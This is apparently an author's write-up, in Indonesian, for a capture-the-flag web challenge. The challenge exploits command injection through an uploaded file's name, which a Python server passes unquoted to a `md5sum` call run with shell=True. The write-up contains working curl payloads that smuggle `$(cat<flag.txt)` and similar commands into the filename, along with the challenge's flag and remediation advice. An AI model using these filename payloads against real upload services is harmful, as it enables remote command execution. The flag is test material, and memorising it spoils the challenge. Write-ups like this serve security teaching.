# AUTHOR_WRITEUP — Upload Arsenal (Challenge 15)

## 1. Challenge Overview

Avatar service "hardened" v2.0: validasi 3 lapis (ekstensi allowlist `.png/.jpg/.jpeg/.gif`,
Content-Type `image/*`, magic bytes). File disimpan dengan basename asli di `/app/uploads/`,
disajikan statis. Setelah simpan, server menjalankan checksum shell dan menampilkan outputnya.
Flag di `/app/flag.txt` (mode 640, readable oleh user `ctf`).

## 2. Intended Vulnerability

Command injection via filename dalam perintah shell `md5sum {path}` (unquoted, `shell=True`).
Validasi file kuat, tapi nama file mengalir mentah ke shell.

## 3. Vulnerable Code

`src/app.py:upload`:

```python
ext = os.path.splitext(filename)[1].lower()
if ext not in ALLOWED_EXT: ...        # layer 1
if not ctype.startswith("image/"): ...  # layer 2
if not any(data.startswith(s) ...): ... # layer 3
path = os.path.join(UPLOAD_FOLDER, filename)
...
out = subprocess.check_output(f"md5sum {path}", shell=True, ...)  # VULN: unquoted
```

## 4. Why it is Vulnerable

Developer memvalidasi *isi* file dengan benar (magic bytes menghentikan polyglot `.py`/`.php`
murahan ala challenge 06), tapi lupa bahwa *nama* file juga input user. `os.path.basename`
mencegah traversal, bukan injeksi shell. f-string + `shell=True` tanpa quoting mengeksekusi
metacharacter dalam nama file. Output perintah ditampilkan sebagai "checksum" → oracle langsung.

## 5. Recon

1. `GET /` → klaim 3 lapis validasi + checksum + original filename kept.
2. Upload `shell.php` → ditolak lapis 1 (ekstensi).
3. Upload `pwn.png` + `Content-Type: text/plain` → ditolak lapis 2.
4. Upload teks rename `.png` + `image/png` → ditolak lapis 3 (magic bytes).
5. Upload PNG asli → lolos semua, response menampilkan `checksum: <md5> /app/uploads/...` → perintah shell terkonfirmasi.

## 6. Intended Exploitation

```bash
# buat PNG valid minimal (1x1)
python3 -c "open('/tmp/x.png','wb').write(bytes.fromhex('89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de0000000c4944415478da6360000000020001e221bc330000000049454e44ae426082'))"

# 1. deteksi injeksi: echo marker
curl -s -F 'file=@/tmp/x.png;type=image/png;filename="a$(echo MARKER123).png"' \
  http://localhost:8015/upload | grep -o "MARKER123\|checksum[^<]*" | head -2

# 2. baca flag — output muncul di field checksum
# (basename() memotong '/' — gunakan relative path; cwd app adalah /app)
curl -s -F 'file=@/tmp/x.png;type=image/png;filename="x$(cat<flag.txt).png"' \
  http://localhost:8015/upload | grep -o "OWL{[^}]*}"
# → OWL{upl04d_f1l3n4m3_cmdi_pwn3d_4rs3n4l_15e7a3}
```

Alternatif: `a;cat${IFS}flag.txt;.png` atau backtick. `$()` paling andal karena tanpa spasi.

## 7. Flag Location

`/app/flag.txt` di container (bukan di uploads/, tidak di-serve statis).
Flag: `OWL{upl04d_f1l3n4m3_cmdi_pwn3d_4rs3n4l_15e7a3}`. Hanya terbaca via RCE dalam container.

## 8. Expected Result

Upload gambar valid dengan nama beracun → perintah tereksekusi → flag muncul di output checksum.

## 9. Difficulty Reasoning

Tersulit di batch (mendekati Hard) tapi tetap Medium+: butuh (1) menghormati 3 lapis validasi
alih-alih melawannya, (2) menyadari output checksum = output shell, (3) memindahkan vektor dari
konten file ke nama file. Deterministik, tanpa kernel/container-escape/browser-exploit.

## 10. Remediation

- Jangan gunakan `shell=True`; gunakan argv list: `subprocess.check_output(["md5sum", path])`.
- Jika shell tak terhindarkan: `shlex.quote(path)`.
- Sanitasi/rename file saat simpan (UUID + ekstensi allowlist), jangan pakai nama asli untuk perintah.
- Hitung checksum di-process (hashlib), bukan via shell.
